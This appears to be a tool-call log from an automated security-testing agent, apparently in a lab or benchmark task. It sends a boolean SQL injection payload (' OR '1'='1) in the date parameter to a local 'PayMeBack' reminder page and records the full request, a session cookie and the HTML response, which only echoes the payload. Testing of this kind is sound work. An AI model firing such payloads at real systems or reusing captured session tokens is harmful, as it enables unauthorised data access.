# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-3
- **Identifier**: sqli_remind_date_boolean_with_
- **Call ID**: 3KupsWxptMCyJh4SeNnyOWy1Vgb

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=.eJwlzrkNwzAMAMBdVKcgZfGxlzEoPnBaO66C7J4AuQnu3fY68zra9jrvfLT9GW1rHB3QVhcOUJtAUoUk6BG6MjL1ZTCMLuCT2As7FmqQZRANAZurkgYvXS2h1F1GWI3RTVTFpcB6OlcSIoA6YubUBV210qn9IveV53-D7fMFgckvCg.atYe3A.a9JRXFGn7tOTwSdi0O5wJK1_Q2E'
https: auto
method: GET
query-params: date=' OR '1'='1
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:5003/remind
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:5003/remind)
[info] request packet (430 bytes):
GET /remind?date=%27+OR+%271%27%3D%271 HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=.eJwlzrkNwzAMAMBdVKcgZfGxlzEoPnBaO66C7J4AuQnu3fY68zra9jrvfLT9GW1rHB3QVhcOUJtAUoUk6BG6MjL1ZTCMLuCT2As7FmqQZRANAZurkgYvXS2h1F1GWI3RTVTFpcB6OlcSIoA6YubUBV210qn9IveV53-D7fMFgckvCg.atYe3A.a9JRXFGn7tOTwSdi0O5wJK1_Q2E


[info] remote 127.0.0.1:5003 is open
[info] dns: 250ns, connect: 157.631µs, server: 12.29763ms, total: 23.065772ms
[info] response: HTTP/1.1 200 OK (body size: 1534)
[info] response packet [size:1723] saved to /home/djx/yakit-projects/temp/http-response-2797540260.txt
[info] response packet (1723 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.6 Python/3.8.17
Date: Tue, 15 Dec 2026 13:45:14 GMT
Content-Type: text/html; charset=utf-8
Vary: Cookie
Connection: close
Content-Length: 1534

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Reminder </title>
    <link rel="stylesheet" href="https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css"> 
</head>
<body>
    <nav class="navbar navbar-expand-lg navbar-dark bg-dark">
        <a class="navbar-brand" href="/transactions">PayMeBack</a>
        <div class="collapse navbar-collapse" id="navbarNav">
            <ul class="navbar-nav">
                
                <li class="nav-item">
                    <a class="nav-link" href="/transactions">Transactions</a>
                </li>
                <li class="nav-item">
                    <a class="nav-link" href="/add_transaction">Add Transaction</a>
                </li>
                <li class="nav-item">
                    <a class="nav-link" href="/logout">Logout</a>
                </li>
                
            </ul>
        </div>
    </nav>
    <div class="container mt-4">
        
<h2>Reminder</h2>
<div class="alert alert-info">
    <p> 
    Reminder will be sent on &#39; OR &#39;1&#39;=&#39;1
    </p>
</div>
<a href="/transactions">Back to Transactions</a>

    </div>
    <script src="https://code.jquery.com/jquery-3.5.1.slim.min.js"></script>
    <script src="https://cdn.jsdelivr.net/npm/@popperjs/core@2.9.2/dist/umd/popper.min.js"></script>
    <script src="https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/js/bootstrap.min.js"></script>
</body>
</html>
``````````

## STDERR

(empty)
